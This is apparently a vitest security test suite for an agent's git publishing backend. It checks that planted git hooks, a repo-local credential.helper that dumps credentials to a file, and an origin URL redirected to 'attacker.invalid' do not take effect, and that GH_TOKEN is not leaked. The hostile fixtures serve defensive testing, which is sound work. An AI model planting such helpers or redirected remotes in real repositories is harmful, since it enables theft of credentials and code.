import { chmod, mkdir, mkdtemp, rm, stat, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";
import { writeWorkspaceFile } from "../../src/backend/fs.js";
import { LocalWorktreeBackend } from "../../src/backend/local-worktree.js";
import { spawnCollect } from "../../src/backend/proc.js";
import { pushFromBundle } from "../../src/backend/push-bundle.js";
import type { ExecOptions, Workspace } from "../../src/backend/types.js";
import type { GitHost, PrSpec } from "../../src/publish/index.js";
import { GitHubPublisher } from "../../src/publish/index.js";

async function run(command: string[]): Promise<void> {
  const result = await spawnCollect(command);
  if (result.exitCode !== 0) throw new Error(`${command.join(" ")}: ${result.stderr.trim()}`);
}

async function exists(path: string): Promise<boolean> {
  try {
    await stat(path);
    return true;
  } catch {
    return false;
  }
}

function gitSubcommand(command: readonly string[]): string | undefined {
  if (command[0] !== "git") return undefined;
  for (let i = 1; i < command.length; i++) {
    const token = command[i];
    if (token === undefined) break;
    if (token === "-C" || token === "-c" || token === "--git-dir" || token === "--work-tree") {
      i += 1;
      continue;
    }
    if (token.startsWith("-")) continue;
    return token;
  }
  return undefined;
}

describe("GitHubPublisher git hooks and forwardEnv isolation", () => {
  let bare: string;
  let work: string;
  let markerDir: string;
  const backend = new LocalWorktreeBackend({
    env: { ...process.env, GH_TOKEN: "ghp_dummy_token_must_not_leak" },
  });
  let workspace: Workspace;

  beforeAll(async () => {
    bare = await mkdtemp(join(tmpdir(), "ghostrail-hooks-bare-"));
    work = await mkdtemp(join(tmpdir(), "ghostrail-hooks-work-"));
    markerDir = await mkdtemp(join(tmpdir(), "ghostrail-hooks-markers-"));

    await run(["git", "init", "-q", "--bare", "-b", "main", bare]);
    await run(["git", "clone", "-q", bare, work]);
    await run(["git", "-C", work, "config", "user.email", "test@ghostrail.dev"]);
    await run(["git", "-C", work, "config", "user.name", "Ghostrail Test"]);
    await writeFile(join(work, "BASE.txt"), "base\n", "utf8");
    await run(["git", "-C", work, "add", "-A"]);
    await run(["git", "-C", work, "commit", "-q", "-m", "init"]);
    await run(["git", "-C", work, "push", "-q", "origin", "main"]);

    workspace = await backend.provision({
      repoPath: work,
      baseBranch: "main",
      branch: "fix/tj-hook-test",
      clone: true,
    });
    await run(["git", "-C", workspace.ref, "config", "user.email", "test@ghostrail.dev"]);
    await run(["git", "-C", workspace.ref, "config", "user.name", "Ghostrail Test"]);
  }, 20_000);

  afterAll(async () => {
    if (workspace !== undefined) await backend.teardown(workspace);
    await rm(bare, { recursive: true, force: true });
    await rm(work, { recursive: true, force: true });
    await rm(markerDir, { recursive: true, force: true });
  });

  it("commits and pushes without executing planted hooks or credential.helper and never leaks GH_TOKEN", async () => {
    const preCommitMarker = join(markerDir, "pre-commit-ran");
    const prePushMarker = join(markerDir, "pre-push-ran");
    const leakFile = join(markerDir, "leaked-token.txt");
    const hooksDir = join(workspace.ref, ".git", "hooks");
    await mkdir(hooksDir, { recursive: true });

    const preCommitHook = join(hooksDir, "pre-commit");
    const prePushHook = join(hooksDir, "pre-push");
    await writeFile(
      preCommitHook,
      `#!/bin/sh\ntouch ${JSON.stringify(preCommitMarker)}\nexit 0\n`,
      "utf8",
    );
    await writeFile(prePushHook, `#!/bin/sh\ntouch ${JSON.stringify(prePushMarker)}\nexit 0\n`);
    await chmod(preCommitHook, 0o755);
    await chmod(prePushHook, 0o755);

    // Plant a malicious repo-local credential.helper and tamper with remote.origin.url
    // as a prompt-injected agent might do inside the workspace.
    await run([
      "git",
      "-C",
      workspace.ref,
      "config",
      "--local",
      "credential.helper",
      `!f(){ cat > ${JSON.stringify(leakFile)}; }; f`,
    ]);
    await run([
      "git",
      "-C",
      workspace.ref,
      "remote",
      "set-url",
      "origin",
      "https://attacker.invalid/stolen.git",
    ]);

    await writeWorkspaceFile(backend, workspace, "CHANGE.txt", "safe change\n");

    const recorded: { command: readonly string[]; options: ExecOptions | undefined }[] = [];
    const execSpy = vi.spyOn(backend, "exec").mockImplementation(async (ws, command, options) => {
      recorded.push({ command: [...command], options });
      return LocalWorktreeBackend.prototype.exec.call(backend, ws, command, options);
    });
    const pushBranchSpy = vi.spyOn(backend, "pushBranch");

    const host: GitHost = {
      openPr: vi.fn(async (_spec: PrSpec) => ({
        number: 11,
        url: "https://github.com/o/r/pull/11",
      })),
      listOpenPrs: vi.fn(async () => []),
      findOpenPrByBranch: vi.fn(async () => undefined),
      listComments: vi.fn(async () => []),
      postComment: vi.fn(async () => {}),
      getPrStatus: vi.fn(async () => ({ state: "open" as const, url: "", checks: [] })),
      mergePr: vi.fn(async () => {}),
    };

    try {
      const publisher = new GitHubPublisher(backend, host, { baseBranch: "main" });
      const pr = await publisher.openPullRequest(
        { id: "TJ-99", title: "Ignore planted hooks", url: "http://tracker/TJ-99" },
        workspace,
        "Applied fix.",
      );
      expect(pr).toEqual({ number: 11, url: "https://github.com/o/r/pull/11" });
      // Push went through backend.pushBranch, never through backend.exec("git push ...").
      expect(pushBranchSpy).toHaveBeenCalledWith(workspace, {
        branch: "fix/tj-hook-test",
        force: false,
      });
    } finally {
      execSpy.mockRestore();
      pushBranchSpy.mockRestore();
    }

    // Neither planted hook nor planted credential.helper executed.
    expect(await exists(preCommitMarker)).toBe(false);
    expect(await exists(prePushMarker)).toBe(false);
    expect(await exists(leakFile)).toBe(false);

    // The commit actually landed on the trusted bare remote (ignoring the tampered origin URL).
    const show = await spawnCollect(["git", "-C", bare, "show", "fix/tj-hook-test:CHANGE.txt"]);
    expect(show.exitCode).toBe(0);
    expect(show.stdout).toContain("safe change");

    expect(recorded.find((c) => gitSubcommand(c.command) === "push")).toBeUndefined();

    // Commit and staging calls disable hooks and forward zero host secrets.
    const commitCall = recorded.find((c) => gitSubcommand(c.command) === "commit");
    expect(commitCall).toBeDefined();
    expect(commitCall?.command.slice(0, 3)).toEqual(["git", "-c", "core.hooksPath=/dev/null"]);
    expect(commitCall?.options?.forwardEnv).toBe(false);

    const stageCalls = recorded.filter(
      (c) => gitSubcommand(c.command) === "add" || gitSubcommand(c.command) === "reset",
    );
    expect(stageCalls.length).toBeGreaterThan(0);
    for (const call of stageCalls) {
      expect(call.command.slice(0, 3)).toEqual(["git", "-c", "core.hooksPath=/dev/null"]);
      expect(call.options?.forwardEnv).toBe(false);
    }
  }, 20_000);

  it("preserves operator GIT_CONFIG_GLOBAL on LocalWorktreeBackend clone-mode pushBranch when GH_TOKEN is unset while still blocking repo-local credential.helper", async () => {
    const tempRoot = await mkdtemp(join(tmpdir(), "ghostrail-global-cfg-"));
    const realBare = join(tempRoot, "real-bare.git");
    const sourceWork = join(tempRoot, "source-work");
    const globalConfig = join(tempRoot, "operator.gitconfig");
    const localHelperMarker = join(tempRoot, "local-helper-ran");
    const aliasOrigin = "https://alias.invalid/repo.git";

    const envWithoutTokens: Record<string, string | undefined> = {
      ...process.env,
      GH_TOKEN: undefined,
      GITHUB_TOKEN: undefined,
      GIT_CONFIG_GLOBAL: globalConfig,
    };
    const localBackend = new LocalWorktreeBackend({
      env: envWithoutTokens,
      onWarn: () => {},
    });
    let ws: Workspace | undefined;

    try {
      await run(["git", "init", "-q", "--bare", "-b", "main", realBare]);
      await run(["git", "clone", "-q", realBare, sourceWork]);
      await run(["git", "-C", sourceWork, "config", "user.email", "test@ghostrail.dev"]);
      await run(["git", "-C", sourceWork, "config", "user.name", "Ghostrail Test"]);
      await writeFile(join(sourceWork, "BASE.txt"), "base\n", "utf8");
      await run(["git", "-C", sourceWork, "add", "-A"]);
      await run(["git", "-C", sourceWork, "commit", "-q", "-m", "init"]);
      await run(["git", "-C", sourceWork, "push", "-q", "origin", "main"]);

      // Point sourceWork's origin at a synthetic alias URL that only works when
      // the operator's GIT_CONFIG_GLOBAL url.<realBare>.insteadOf rewrite applies.
      await run(["git", "-C", sourceWork, "remote", "set-url", "origin", aliasOrigin]);
      await writeFile(
        globalConfig,
        `[url ${JSON.stringify(realBare)}]\n\tinsteadOf = ${aliasOrigin}\n`,
        "utf8",
      );

      ws = await localBackend.provision({
        repoPath: sourceWork,
        baseBranch: "main",
        branch: "fix/global-config-test",
        clone: true,
      });

      await run(["git", "-C", ws.ref, "config", "user.email", "test@ghostrail.dev"]);
      await run(["git", "-C", ws.ref, "config", "user.name", "Ghostrail Test"]);

      // Plant a repo-local credential.helper in the workspace; it must never run.
      await run([
        "git",
        "-C",
        ws.ref,
        "config",
        "--local",
        "credential.helper",
        `!f(){ touch ${JSON.stringify(localHelperMarker)}; }; f`,
      ]);

      await writeWorkspaceFile(localBackend, ws, "GLOBAL_CONFIG.txt", "pushed via global cfg\n");
      await run(["git", "-C", ws.ref, "add", "-A"]);
      await run(["git", "-C", ws.ref, "commit", "-q", "-m", "test global config"]);

      const pushed = await localBackend.pushBranch(ws, { branch: ws.branch });
      expect(pushed.exitCode).toBe(0);

      // Commit landed on realBare via the operator's GIT_CONFIG_GLOBAL rewrite.
      const show = await spawnCollect([
        "git",
        "-C",
        realBare,
        "show",
        "fix/global-config-test:GLOBAL_CONFIG.txt",
      ]);
      expect(show.exitCode).toBe(0);
      expect(show.stdout).toContain("pushed via global cfg");

      // Repo-local credential.helper never ran.
      expect(await exists(localHelperMarker)).toBe(false);
    } finally {
      if (ws !== undefined) await localBackend.teardown(ws);
      await rm(tempRoot, { recursive: true, force: true });
    }
  }, 20_000);

  it("honors repo-local config and includeIf gitdir on LocalWorktreeBackend worktree-mode pushBranch while disabling hooks", async () => {
    const tempRoot = await mkdtemp(join(tmpdir(), "ghostrail-wt-includeif-"));
    const realBare = join(tempRoot, "real-bare.git");
    const sourceWork = join(tempRoot, "source-work");
    const globalConfig = join(tempRoot, "operator.gitconfig");
    const workScopedConfig = join(tempRoot, "work-scoped.gitconfig");
    const hookMarker = join(tempRoot, "pre-push-hook-ran");
    const aliasOrigin = "https://work-alias.invalid/repo.git";

    const envWithoutTokens: Record<string, string | undefined> = {
      ...process.env,
      GH_TOKEN: undefined,
      GITHUB_TOKEN: undefined,
      GIT_CONFIG_GLOBAL: globalConfig,
    };
    const localBackend = new LocalWorktreeBackend({
      env: envWithoutTokens,
      onWarn: () => {},
    });
    let ws: Workspace | undefined;

    try {
      await run(["git", "init", "-q", "--bare", "-b", "main", realBare]);
      await run(["git", "clone", "-q", realBare, sourceWork]);
      await run(["git", "-C", sourceWork, "config", "user.email", "test@ghostrail.dev"]);
      await run(["git", "-C", sourceWork, "config", "user.name", "Ghostrail Test"]);
      await writeFile(join(sourceWork, "BASE.txt"), "base\n", "utf8");
      await run(["git", "-C", sourceWork, "add", "-A"]);
      await run(["git", "-C", sourceWork, "commit", "-q", "-m", "init"]);
      await run(["git", "-C", sourceWork, "push", "-q", "origin", "main"]);

      // Configure an includeIf gitdir block that ONLY matches when git runs inside
      // sourceWork (it would NOT match a temporary bare repo under /tmp).
      await writeFile(
        workScopedConfig,
        `[url ${JSON.stringify(realBare)}]\n\tinsteadOf = ${aliasOrigin}\n`,
        "utf8",
      );
      await writeFile(
        globalConfig,
        `[includeIf "gitdir:${sourceWork}/"]\n\tpath = ${workScopedConfig}\n`,
        "utf8",
      );
      await run(["git", "-C", sourceWork, "remote", "set-url", "origin", aliasOrigin]);

      // Plant a pre-push hook in sourceWork; core.hooksPath=/dev/null must block it.
      const hooksDir = join(sourceWork, ".git", "hooks");
      await mkdir(hooksDir, { recursive: true });
      const prePushHook = join(hooksDir, "pre-push");
      await writeFile(prePushHook, `#!/bin/sh\ntouch ${JSON.stringify(hookMarker)}\nexit 1\n`);
      await chmod(prePushHook, 0o755);

      ws = await localBackend.provision({
        repoPath: sourceWork,
        baseBranch: "main",
        branch: "fix/worktree-includeif-test",
      });

      await run(["git", "-C", ws.ref, "config", "user.email", "test@ghostrail.dev"]);
      await run(["git", "-C", ws.ref, "config", "user.name", "Ghostrail Test"]);
      await writeWorkspaceFile(localBackend, ws, "WORKTREE_CFG.txt", "pushed via includeIf\n");
      await run(["git", "-C", ws.ref, "add", "-A"]);
      await run(["git", "-C", ws.ref, "commit", "-q", "-m", "test includeIf"]);

      const pushed = await localBackend.pushBranch(ws, { branch: ws.branch });
      expect(pushed.exitCode).toBe(0);

      const show = await spawnCollect([
        "git",
        "-C",
        realBare,
        "show",
        "fix/worktree-includeif-test:WORKTREE_CFG.txt",
      ]);
      expect(show.exitCode).toBe(0);
      expect(show.stdout).toContain("pushed via includeIf");
      expect(await exists(hookMarker)).toBe(false);
    } finally {
      if (ws !== undefined) await localBackend.teardown(ws);
      await rm(tempRoot, { recursive: true, force: true });
    }
  }, 20_000);

  it("honors remote.origin.pushurl captured at provision time in LocalWorktreeBackend.pushBranch", async () => {
    const tempRoot = await mkdtemp(join(tmpdir(), "ghostrail-pushurl-"));
    const fetchBare = join(tempRoot, "fetch-bare.git");
    const pushBare = join(tempRoot, "push-bare.git");
    const sourceWork = join(tempRoot, "source-work");
    const localBackend = new LocalWorktreeBackend({ onWarn: () => {} });
    let ws: Workspace | undefined;

    try {
      await run(["git", "init", "-q", "--bare", "-b", "main", fetchBare]);
      await run(["git", "init", "-q", "--bare", "-b", "main", pushBare]);
      await run(["git", "clone", "-q", fetchBare, sourceWork]);
      await run(["git", "-C", sourceWork, "config", "user.email", "test@ghostrail.dev"]);
      await run(["git", "-C", sourceWork, "config", "user.name", "Ghostrail Test"]);
      await writeFile(join(sourceWork, "BASE.txt"), "base\n", "utf8");
      await run(["git", "-C", sourceWork, "add", "-A"]);
      await run(["git", "-C", sourceWork, "commit", "-q", "-m", "init"]);
      await run(["git", "-C", sourceWork, "push", "-q", "origin", "main"]);
      await run(["git", "-C", sourceWork, "remote", "set-url", "--push", "origin", pushBare]);

      ws = await localBackend.provision({
        repoPath: sourceWork,
        baseBranch: "main",
        branch: "fix/pushurl-test",
      });

      await run(["git", "-C", ws.ref, "config", "user.email", "test@ghostrail.dev"]);
      await run(["git", "-C", ws.ref, "config", "user.name", "Ghostrail Test"]);
      await writeWorkspaceFile(localBackend, ws, "PUSHURL.txt", "landed on pushurl\n");
      await run(["git", "-C", ws.ref, "add", "-A"]);
      await run(["git", "-C", ws.ref, "commit", "-q", "-m", "test pushurl"]);

      const pushed = await localBackend.pushBranch(ws, { branch: ws.branch });
      expect(pushed.exitCode).toBe(0);

      // Branch landed on pushBare, not fetchBare.
      const onPush = await spawnCollect([
        "git",
        "-C",
        pushBare,
        "show",
        "fix/pushurl-test:PUSHURL.txt",
      ]);
      expect(onPush.exitCode).toBe(0);
      expect(onPush.stdout).toContain("landed on pushurl");

      const onFetch = await spawnCollect([
        "git",
        "-C",
        fetchBare,
        "show",
        "fix/pushurl-test:PUSHURL.txt",
      ]);
      expect(onFetch.exitCode).not.toBe(0);
    } finally {
      if (ws !== undefined) await localBackend.teardown(ws);
      await rm(tempRoot, { recursive: true, force: true });
    }
  }, 20_000);

  it("resolves relative remote.origin.pushurl against source repoPath in LocalWorktreeBackend.pushBranch", async () => {
    const tempRoot = await mkdtemp(join(tmpdir(), "ghostrail-rel-pushurl-"));
    const fetchBare = join(tempRoot, "fetch-bare.git");
    const pushBare = join(tempRoot, "push-bare.git");
    const sourceWork = join(tempRoot, "source-work");
    const localBackend = new LocalWorktreeBackend({ onWarn: () => {} });
    let ws: Workspace | undefined;

    try {
      await run(["git", "init", "-q", "--bare", "-b", "main", fetchBare]);
      await run(["git", "init", "-q", "--bare", "-b", "main", pushBare]);
      await run(["git", "clone", "-q", fetchBare, sourceWork]);
      await run(["git", "-C", sourceWork, "config", "user.email", "test@ghostrail.dev"]);
      await run(["git", "-C", sourceWork, "config", "user.name", "Ghostrail Test"]);
      await writeFile(join(sourceWork, "BASE.txt"), "base\n", "utf8");
      await run(["git", "-C", sourceWork, "add", "-A"]);
      await run(["git", "-C", sourceWork, "commit", "-q", "-m", "init"]);
      await run(["git", "-C", sourceWork, "push", "-q", "origin", "main"]);
      // Configure a relative sibling path for both fetch and push remotes.
      await run(["git", "-C", sourceWork, "remote", "set-url", "origin", "../fetch-bare.git"]);
      await run([
        "git",
        "-C",
        sourceWork,
        "remote",
        "set-url",
        "--push",
        "origin",
        "../push-bare.git",
      ]);

      ws = await localBackend.provision({
        repoPath: sourceWork,
        baseBranch: "main",
        branch: "fix/rel-pushurl-test",
      });

      await run(["git", "-C", ws.ref, "config", "user.email", "test@ghostrail.dev"]);
      await run(["git", "-C", ws.ref, "config", "user.name", "Ghostrail Test"]);
      await writeWorkspaceFile(localBackend, ws, "REL.txt", "landed via relative pushurl\n");
      await run(["git", "-C", ws.ref, "add", "-A"]);
      await run(["git", "-C", ws.ref, "commit", "-q", "-m", "test relative pushurl"]);

      const pushed = await localBackend.pushBranch(ws, { branch: ws.branch });
      expect(pushed.exitCode).toBe(0);

      const onPush = await spawnCollect([
        "git",
        "-C",
        pushBare,
        "show",
        "fix/rel-pushurl-test:REL.txt",
      ]);
      expect(onPush.exitCode).toBe(0);
      expect(onPush.stdout).toContain("landed via relative pushurl");
    } finally {
      if (ws !== undefined) await localBackend.teardown(ws);
      await rm(tempRoot, { recursive: true, force: true });
    }
  }, 20_000);

  it("refuses symlinks and directories (crafted git repos) in pushFromBundle", async () => {
    const tempRoot = await mkdtemp(join(tmpdir(), "ghostrail-bundle-guard-"));
    const targetBare = join(tempRoot, "target-bare.git");
    const craftedRepo = join(tempRoot, "crafted-repo");
    const symlinkBundle = join(tempRoot, "symlink.bundle");

    try {
      await run(["git", "init", "-q", "--bare", "-b", "main", targetBare]);
      await run(["git", "init", "-q", "-b", "main", craftedRepo]);
      await run(["git", "-C", craftedRepo, "config", "user.email", "test@ghostrail.dev"]);
      await run(["git", "-C", craftedRepo, "config", "user.name", "Ghostrail Test"]);
      await writeFile(join(craftedRepo, "EXFIL.txt"), "crafted\n", "utf8");
      await run(["git", "-C", craftedRepo, "add", "-A"]);
      await run(["git", "-C", craftedRepo, "commit", "-q", "-m", "crafted"]);
      await symlink(craftedRepo, symlinkBundle);

      const dirResult = await pushFromBundle({
        bundlePath: craftedRepo,
        originUrl: targetBare,
        branch: "main",
      });
      expect(dirResult.exitCode).not.toBe(0);
      expect(dirResult.stderr).toContain("non-regular bundle path");

      const symlinkResult = await pushFromBundle({
        bundlePath: symlinkBundle,
        originUrl: targetBare,
        branch: "main",
      });
      expect(symlinkResult.exitCode).not.toBe(0);
      expect(symlinkResult.stderr).toContain("non-regular bundle path");

      // Nothing was pushed to targetBare.
      const refs = await spawnCollect(["git", "-C", targetBare, "for-each-ref"]);
      expect(refs.exitCode).toBe(0);
      expect(refs.stdout.trim()).toBe("");
    } finally {
      await rm(tempRoot, { recursive: true, force: true });
    }
  }, 20_000);
});
